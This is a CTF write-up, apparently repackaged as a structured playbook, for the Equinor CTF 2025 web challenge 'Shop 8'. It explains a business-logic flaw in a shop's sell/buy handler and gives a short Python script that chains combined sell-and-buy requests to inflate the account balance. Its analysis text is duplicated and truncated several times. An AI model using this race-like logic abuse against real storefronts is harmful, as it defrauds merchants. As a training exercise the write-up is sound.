# Shop 8

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7E0146131D50807D`
> Repository: ept-team/equinor-ctf-2025
> Original path: writeups/web/shop-8/nørds/README.md
> Source: https://github.com/ept-team/equinor-ctf-2025/blob/98ff144e0fb6b99be4d85ddb6eaa17aa6a81568d/writeups/web/shop-8/nørds/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Equinor CTF 2025
**Difficulty:** 

## Description

Visiting the website showed us a products page, where we didnt have to log in. Following the theme of the shop challenges, we had to buy the EPT-totebag which cost 1337kr which we could not yet afford. The only two functionalities the site gave us was either buying or selling the bought products, so we had to find a way to increase our funds.

## Concept

The way the server calculated our balance was a bit weird. It started out with 137 kr and looped over each of our activities (either buy or sell). For each sell it added funds to the balance, and for every buy it removed funds. A snippet can be seen under. /index Since the app used _?_ wildcards for its sql-queries it seemed unlikley that we could do sql-injection, and f.e. add items with negative values. However after reading a bit of the code we stumbled upon the activity function which handled buy or sell requests. /activity When we sell an item it loops over all previous activitities to check how many of that item we currenty have, and if we have over 1 of that item it allows us to sell

## Objective

Reproduce the documented solution for Shop 8 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Analysis
- Analysis (command 2)
- Analysis (command 3)
- Exploit

## Tools

python

## Phases

### analysis: Analysis

The way the server calculated our balance was a bit weird. It started out with 137 kr and looped over each of our activities (either buy or sell). For each sell it added funds to the balance, and for every buy it removed funds. A snippet can be seen under. /index Since the app used _?_ wildcards for its sql-queries it seemed unlikley that we could do sql-injection, and f.e. add items with negative values. However after reading a bit of the code we stumbled upon the activity function which handle

```python
...
    items = cursor.execute("SELECT * FROM items ORDER BY created_at DESC").fetchall()
    items = {item[0]: item[5] for item in items}
    activity = cursor.execute(
        "SELECT * FROM activity WHERE session_id = ? ORDER BY transaction_date ASC",
        (g.session_id,),
    )
    activity = activity.fetchall()
    balance = 137
    for activity in activity:
        if activity[2] == "buy":
            balance -= items[activity[1]]
        elif activity[2] == "sell":
            balance += items[activity[1]]
    ...
```

### analysis: Analysis (command 2)

The way the server calculated our balance was a bit weird. It started out with 137 kr and looped over each of our activities (either buy or sell). For each sell it added funds to the balance, and for every buy it removed funds. A snippet can be seen under. /index Since the app used _?_ wildcards for its sql-queries it seemed unlikley that we could do sql-injection, and f.e. add items with negative values. However after reading a bit of the code we stumbled upon the activity function which handle

```python
@app.route("/activity", methods=["POST"])
def activity():
    db = get_db()
    cursor = db.cursor()
    activity = cursor.execute(
        "SELECT * FROM activity WHERE session_id = ? ORDER BY transaction_date ASC",
        (g.session_id,),
    )

    activity = activity.fetchall()
    items = cursor.execute("SELECT * FROM items ORDER BY created_at DESC").fetchall()
    items = {item[0]: item[5] for item in items}
    if "sell" in request.form:
        item_id = request.form.get("sell")
        owned = 0
        for activity in activity:
            if activity[1] == item_id:
                if activity[2] == "buy":
                    owned += 1
                elif activity[2] == "sell":
                    owned -= 1
        if owned >= 1:
            cursor.execute(
                "INSERT INTO activity (session_id, item_id, type) VALUES (?, ?, 'sell')",
                (g.session_id, item_id),
            )
            activity = [*activity, (g.session_id, item_id, "sell")]
            db.commit()
        else:
            return redirect("/")
    if "buy" in request.form:
        item_id = request.form.get("buy")
        balance = 137
        for activity in activity:
            if activity[2] == "buy":
                balance -= items[activity[1]]
            elif activity[2] == "sell":
                balance += items[activity[1]]

        if balance >= items[item_id]:
            cursor.execute(
                "INSERT INTO activity (session_id, item_id, type) VALUES (?, ?, 'buy')",
                (g.session_id, item_id),
            )
            activity = [*activity, (g.session_id, item_id, "buy")]
            db.commit()
        else:
            return redirect("/")
    return redirect("/")
```

### analysis: Analysis (command 3)

The way the server calculated our balance was a bit weird. It started out with 137 kr and looped over each of our activities (either buy or sell). For each sell it added funds to the balance, and for every buy it removed funds. A snippet can be seen under. /index Since the app used _?_ wildcards for its sql-queries it seemed unlikley that we could do sql-injection, and f.e. add items with negative values. However after reading a bit of the code we stumbled upon the activity function which handle

```python
activity = [*activity, (g.session_id, item_id, "sell")]
```

### exploitation: Exploit

The python script under sequentially sells and buys an even more expensive item for each iteration until we have purchased the ept-totebag which contains the flag. Run the script and check you inventory, and voila _flag_.

```python
import requests

BASE_URL = "http://127.0.0.1:1337/"
SESSION_ID = "SESSION-ID"

items = [
    "joke",
    "life-advice",
    "usb-cable",
    "sticky-notes",
    "pen",
    "calculator",
    "notebook",
    "desk-lamp",
    "mousepad",
    "webcam",
    "phone-stand",
    "speakers",
    "energy-drink",
    "ept-totebag",
]

s = requests.Session()
common_headers = {
    "Accept": "*/*",
    "Cookie": f"session_id={SESSION_ID}",
}
s.headers.update(common_headers)

def buy(item: str):
    s.post(f"{BASE_URL}/activity", data={"buy": item}, allow_redirects=False)

def sell_and_buy(sell_item: str, buy_item: str):
    s.post(
        f"{BASE_URL}/activity",
        data={"sell": sell_item, "buy": buy_item},
        allow_redirects=False,
    )

buy(items[0])
for i in range(1, len(items)):
    sell_and_buy(items[i - 1], items[i])
```

## Source

- Repository: `ept-team/equinor-ctf-2025`
- Path: `writeups/web/shop-8/nørds/README.md`
- Commit: `98ff144e0fb6b99be4d85ddb6eaa17aa6a81568d`
- URL: https://github.com/ept-team/equinor-ctf-2025/blob/98ff144e0fb6b99be4d85ddb6eaa17aa6a81568d/writeups/web/shop-8/nørds/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
